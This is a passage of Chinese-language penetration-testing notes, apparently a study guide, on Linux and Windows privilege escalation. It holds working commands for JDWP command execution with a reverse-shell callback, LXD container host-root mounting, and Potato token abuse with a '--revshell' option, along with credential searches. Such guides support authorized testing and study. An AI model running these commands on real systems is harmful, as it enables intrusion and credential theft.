# 4. 權限提升：先基線，再追高價值線索

<a id="sec-4"></a>

## 4.0 提權判斷卡

```text
身分/OS/架構 → 權限與群組 → credentials → 程序/服務/排程
→ 可寫檔案與特殊權限 → 最小 PoC → proof
```

- 自動化工具只負責找線索。每個 finding 都要回到「誰執行、執行什麼、目前身份能否修改、能否觸發」逐項確認。
- kernel exploit 放最後。設定檔、history、服務、排程、token 與密碼重用通常更快也更穩。
- 只有高權執行、目前身份可控內容、能觸發重新執行三件事同時成立，才算 service/task 提權候選。

固定節奏是「5–10 分鐘人工 context → 一個主要 scanner → 分類候選 → 最小驗證」。不要先把
所有手動命令跑完，也不要從 scanner 第一行讀到最後一行。

## Linux

### Linux 快速人工基線：5–10 分鐘

先確認身份、最明顯的權限邊界與本機攻擊面。這一輪是為了建立 context，不需要等到所有
手動搜尋都做完才跑 linPEAS。

```bash
# 身份、群組、主機與 OS
id; groups; hostname; uname -a; cat /etc/os-release

# sudo、SUID、capabilities
sudo -l
find / -type f -perm -4000 2>/dev/null  # 尋找 SUID 檔案
find / -type f -perm -2000 2>/dev/null  # 尋找 SGID 檔案
getcap -r / 2>/dev/null

# cron、systemd、程序與網路
grep "CRON" /var/log/syslog  # 或 /var/log/cron
ls -la /etc/cron.*
cat /etc/crontab

systemctl list-timers --all
ps auxww
ss -lntup

# secrets、常見高價值可寫路徑
grep -RniE --include='*.conf' --include='*.config' --include='*.ini' \
  --include='*.env' --include='*.yml' --include='*.yaml' \
  'pass(word)?|pwd|secret|token|api[_-]?key' /var/www /opt /home 2>/dev/null
find /etc/cron* /etc/systemd/system /usr/local /opt /var/www \
  -writable \( -type f -o -type d \) -ls 2>/dev/null
```

不要用 `find / -writable ... | head` 判斷「沒有可寫檔案」；排序與前 100 筆沒有安全意義，
也可能剛好截掉真正的候選。優先查 `sudo`、可寫 cron/service/script、SUID、capability、
SSH key、Web/DB config、Docker/LXD、NFS。每條路徑都回到實際 ACL 與執行者。

### Linux 自動化與候選收斂

快速人工基線後就跑一個主要 scanner，不要等到完全沒方向才跑。linPEAS 負責完整收集，
人工命令負責確認 finding；LinEnum 與 unix-privesc-check 是 linPEAS 無法執行或結果異常時的備案。

```bash
# 主要 baseline。保留完整輸出，之後只用搜尋縮小範圍
./linpeas.sh 2>&1 | tee loot/linpeas.txt

# ANSI 顏色妨礙搜尋時，產生無顏色副本；不要覆蓋原始輸出
sed -r 's/\x1B\[[0-9;]*[mK]//g' loot/linpeas.txt > loot/linpeas-clean.txt
grep -Eni -C 3 'sudo|suid|capabilit|cron|systemd|writable|password|secret|docker|lxd|nfs|127\.0\.0\.1|localhost' loot/linpeas-clean.txt

# 備案，不需要三個 scanner 全跑
./LinEnum.sh -r loot/linenum.txt
./unix-privesc-check standard | tee loot/unix-privesc.txt
```

```text
1. 身份邊界：sudo / SUID / capabilities / groups
   → 查 GTFOBins、參數限制、相對路徑、環境變數與 library ACL
2. 高權執行：root cron / systemd / process
   → 查完整 command、工作目錄、執行頻率與真正執行者
3. 可控內容：script / config / binary / parent directory
   → 用 ls -la、namei -l、getfacl 確認目前身份實際可寫
4. Credentials 與邊界：history / Web/DB config / SSH key / localhost / container / NFS
   → 回測服務、轉發 localhost，或確認 group、mount、UID/GID
```

搜尋結果只負責縮小範圍。每個候選都寫成「高權程序執行什麼 → 目前身份能控制哪個輸入
→ 如何觸發 → 最小 PoC」。某一類沒有結果才換下一類，不要在完整輸出中從頭漫無目的地讀。

常見候選包括 `vim`、`find`、`awk`、`nmap`、`openvpn` 等可 escape 的 `sudo` binary。只有 `sudo -l` 明確允許且參數未被 wrapper 鎖死時，才查 GTFOBins。

### Linux 特殊路徑：JDWP

Java process 若以高權限啟動未驗證的 JDWP listener，可以透過 JVM 執行 command。
先確認 listener、綁定位址與 process owner；只看到 Java 或 port 8000 還不夠。

```bash
ps -efww | grep -iE 'java|jdwp|dt_socket|xrunjdwp'
ss -lntp
tr '\0' ' ' < /proc/<PID>/cmdline; echo
```

高價值參數：

```text
-agentlib:jdwp=transport=dt_socket,server=y,suspend=n,address=127.0.0.1:8000
-Xrunjdwp:transport=dt_socket,server=y,suspend=n,address=8000
```

`server=y` 表示 JVM 等待 debugger；`address` 決定是否需要轉發；process owner 決定 command
權限。只綁 localhost 時先用第 7 章把 port 拉回 Kali。

```bash
# 先確認 JDWP，再送最小 command。jdwp-shellifier 需要 Python 2
git clone https://github.com/IOActive/jdwp-shellifier.git
cd jdwp-shellifier
python2 jdwp-shellifier.py -t <JDWP_HOST> -p <JDWP_PORT>
python2 jdwp-shellifier.py -t <JDWP_HOST> -p <JDWP_PORT> --cmd 'id'
```

Command 不一定回顯，複雜的 redirect、pipe 或 reverse shell 先寫成 script，再讓
`Runtime.exec()` 執行 script。工具在等 breakpoint 時，要對 Java 服務送一個正常 request；
必要時再依程式行為調整 `--break-on`。

```bash
# 複雜 payload 先寫成 script，避免 Runtime.exec() 對 pipe、redirect 與 quoting 解析不一致
chmod +x /tmp/callback.sh
rlwrap nc -lvnp <CALLBACK_PORT>
python2 jdwp-shellifier.py -t <JDWP_HOST> -p <JDWP_PORT> --cmd '/tmp/callback.sh'
```

若沒有回顯，先把 `id` 寫到 `/tmp/jdwp-id`，或對自己可控的 HTTP/SMB listener 做一次
連線驗證。這比直接判定 exploit 失敗更可靠。

### Linux 特殊路徑：LXD／LXC

目前使用者在 `lxd` 群組，且能建立 privileged container 與掛載 host filesystem 時，
可以把主機根目錄掛進 container。先用 `id`、`lxc version` 和 `lxc image list` 確認前提。

攻擊機先用 [lxd-alpine-builder](https://github.com/saghul/lxd-alpine-builder) 準備小型 image，
再把產生的 `alpine-*.tar.gz` 傳到目標：

```bash
git clone https://github.com/saghul/lxd-alpine-builder.git
cd lxd-alpine-builder
./build-alpine
```

```bash
id
lxc image import ./alpine-*.tar.gz --alias privesc-image
lxc init privesc-image privesc -c security.privileged=true
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
lxc start privesc
lxc exec privesc /bin/sh
```

Container 內的 `/mnt/root` 是 host filesystem。先讀目標 proof、確認 UID 與 mount；
不要為了證明路徑去改 `/etc/passwd`、`sudoers` 或植入 SSH key。若 image import、
`security.privileged` 或 disk device 被 policy 阻擋，這條路徑不成立，回到其他提權線索。

## Windows

### Windows 1. 身份、權限、系統與網路

```batch
:: 目前帳號、群組與 token privileges
whoami /all
whoami /groups
whoami /priv
net user <USER>
net user Administrator
net localgroup
net localgroup Administrators

:: 系統、程序、連線與路由
systeminfo
ipconfig /all
tasklist /v
netstat -ano
route print

:: 磁碟
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

```powershell
# 本機帳號與群組
Get-LocalUser
Get-LocalGroup
Get-LocalGroupMember Administrators

# 程序與環境；service/task 的降噪查法放在 Windows 4
Get-Process
Get-ChildItem Env:
```

特別記錄 `SeImpersonatePrivilege`、`SeAssignPrimaryTokenPrivilege`、`SeBackupPrivilege`、`SeTakeOwnershipPrivilege`。privilege 名稱本身不能證明可以提權，還要確認 Windows build、架構、服務 context、工具相容性與 callback。

### Windows 2. 自動化枚舉：只作 baseline

確認身份、build、架構與網路後，任選一個主要 scanner。不要為了增加 finding 把全部工具跑一遍。

```powershell
.\winPEAS.exe

# PowerShell fallback
Import-Module .\PowerUp.ps1
Invoke-AllChecks
```

WinPEAS／PowerUp finding 都只是候選。要補查 service account、檔案 ACL、執行路徑、觸發方式與 callback。

### Windows 3. 軟體與 credential 線索

```powershell
# 已安裝軟體與可疑 binary
Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*' | Select-Object DisplayName,DisplayVersion
Get-ItemProperty 'HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*' | Select-Object DisplayName,DisplayVersion
strings.exe .\<SUSPECT_BINARY>.exe | findstr /i 'pass pwd password user admin'
```

History、AppData、registry、RDCMan／RDG、DPAPI 與 credential 回測集中在
[06. 憑證回收](06-credential-harvesting.md#sec-6)，這裡只負責發現候選。

### Windows 4. Services 與 scheduled tasks

不要先閱讀完整的 service/task 清單。第一輪只保留「第三方路徑、高權執行者、非 Microsoft task」，
再對候選查完整設定與 ACL。

```powershell
# 第三方路徑且由高權內建帳號執行的 service
Get-CimInstance Win32_Service | Where-Object {
    $_.PathName -and
    $_.StartName -match 'LocalSystem|LocalService|NetworkService|Administrator' -and
    $_.PathName -notmatch '(?i)^"?(?:C:\\Windows\\|%SystemRoot%\\|\\SystemRoot\\)'
} | Select-Object Name,State,StartMode,StartName,PathName

# 排除 Microsoft 內建 task，直接顯示執行者與 action
Get-ScheduledTask | Where-Object { $_.TaskPath -notlike '\Microsoft\*' } |
    ForEach-Object {
        $task = $_
        [pscustomobject]@{
            Task = "$($task.TaskPath)$($task.TaskName)"
            RunAs = $task.Principal.UserId
            RunLevel = $task.Principal.RunLevel
            Actions = ($task.Actions | ForEach-Object {
                "$($_.Execute) $($_.Arguments)"
            }) -join '; '
        }
    } | Format-List
```

候選優先級如下：

```text
高權執行者 + 非 Windows binary/script
  → 路徑是否未加引號
  → binary / script / config / parent directory 是否可寫
  → 目前身份能否 restart，或 task 是否會自動觸發
  → 最小 PoC 確認實際執行身份
```

對每個高價值 service/task 固定查執行檔、設定檔與父目錄三層 ACL：

```batch
sc.exe qc <SERVICE_NAME>
icacls "<SERVICE_BINARY>"
icacls "<SERVICE_DIRECTORY>"
icacls "<SERVICE_CONFIG_OR_TASK_SCRIPT>"
```

`SERVICE_START_NAME` 是執行者，`BINARY_PATH_NAME` 是真正被啟動的 command line。
只有目錄可寫，但服務使用已加引號的絕對路徑時，不會自動變成 unquoted service path。

```powershell
# 確認 binary、config、父目錄與 task script ACL
icacls C:\Path\service.exe
icacls C:\Path
icacls C:\Path\config.ini
icacls C:\Path\task.ps1
```

第一輪沒有候選或懷疑 filter 漏掉自訂 Windows 路徑時，才做完整性補查：

```batch
sc.exe queryex type= service state= all
wmic service get name,displayname,pathname,startname,startmode
schtasks /query /fo LIST /v
```

#### Unquoted service path

路徑含空格且未加引號只是候選。要同時確認候選目錄可寫、服務以 `SYSTEM`/Administrator 執行，且目前身份能觸發 restart。

```powershell
# 找出非 Windows 目錄中可能的 unquoted path
wmic service get name,displayname,pathname,startmode | findstr /i /v 'C:\Windows\' | findstr /i /v '"'
icacls 'C:\Program Files\Some Service'
```

#### Writable service binary/config

只有確認 service account、binary/config ACL、停止/啟動權限後，才備份原檔、替換 payload 並重啟：

```batch
:: 先確認服務名稱與權限，再進行最小替換測試
sc.exe qc <SERVICE>
sc.exe stop <SERVICE>
sc.exe start <SERVICE>
```

#### Scheduled task / writable executable

確認 task 的高權限執行者、完整 command line、script/binary ACL 與觸發時間。可寫資料夾本身不能證明能提權。替換後要用 `whoami` 或 proof file 確認結果。

### Windows 5. DLL hijacking

高權限程序載入不存在的 DLL，且攻擊者能寫入搜尋路徑時，才是 DLL hijacking 候選。用 Procmon 尋找 `NAME NOT FOUND` 的 DLL 載入，再檢查目錄 ACL。有 DLL 名稱本身不構成植入理由。

```text
Process Name = <HIGH_PRIV_PROCESS>
Result       = NAME NOT FOUND
Path         ends with .dll
```

### Windows 6. Token abuse / Potato 類

`SeImpersonatePrivilege` 或 `SeAssignPrimaryTokenPrivilege` 存在時，先確認 OS build、架構、服務 context、.NET 與可用 callback，再選相容工具。先用命令執行或寫檔確認 SYSTEM，再建立正式 shell。

```powershell
whoami /priv
sc.exe query spooler
systeminfo | findstr /B /C:'OS Name' /C:'OS Version' /C:'System Type'

# 依工具版本與 --help 選一種 fallback
.\PrintSpoofer64.exe -i -c cmd.exe
.\GodPotato-NET4.exe -cmd 'cmd.exe /c whoami > C:\Windows\Temp\proof-user.txt'
.\SigmaPotato.exe --revshell <LHOST> <LPORT>
```

某個 Potato 失敗時先檢查相容性與 callback，別重複盲跑同一個 payload。接著回到 service、task、credentials 或其他已確認路徑。

### Windows 7. AlwaysInstallElevated、autologon 與 kernel

```batch
:: AlwaysInstallElevated 必須 HKLM 與 HKCU 都為 1
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

:: autologon / unattend
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
dir C:\Windows\Panther\Unattend* /s /b
```

只有兩個 policy 都為 `1` 且能控制 MSI 時，才把 AlwaysInstallElevated 視為路徑。Kernel exploit 是最後手段：先依 `systeminfo` 確認 exact build、架構、hotfix、PoC 前提與失敗風險，並優先使用已驗證的設定錯誤或 credentials。

找到任何明文 `password`、hash、private key、RDCMan/RDP profile 或 autologon value 後，立即回到 [03. 密碼與憑證](03-credentials.md#sec-3) 和 [06. 憑證回收](06-credential-harvesting.md#sec-6) 做 context 驗證。
